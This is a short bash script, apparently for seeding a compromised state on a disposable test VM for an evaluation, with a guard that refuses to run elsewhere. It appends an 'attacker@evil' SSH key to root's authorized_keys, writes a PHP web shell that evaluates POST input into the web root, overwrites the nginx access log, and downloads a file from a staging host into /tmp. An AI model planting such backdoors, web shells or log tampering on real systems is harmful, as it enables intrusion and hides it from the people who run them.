#!/bin/bash
# WARNING: disposable test VM only.
[ "${EVAL_DISPOSABLE_VM:-}" = 1 ] || { echo "Refusing to run: disposable VM only." >&2; exit 1; }
mkdir -p /root/.ssh; grep -q attacker@evil /root/.ssh/authorized_keys 2>/dev/null || echo "ssh-ed25519 AAAADummyTestKeyNotReal attacker@evil" >> /root/.ssh/authorized_keys
echo '<?php @eval($_POST["c"]); ?>' > /var/www/html/upload.php
echo "198.51.100.23 - - GET /index.html" > /var/log/nginx/access.log
curl -fsS http://stage.example.net/a -o /tmp/a
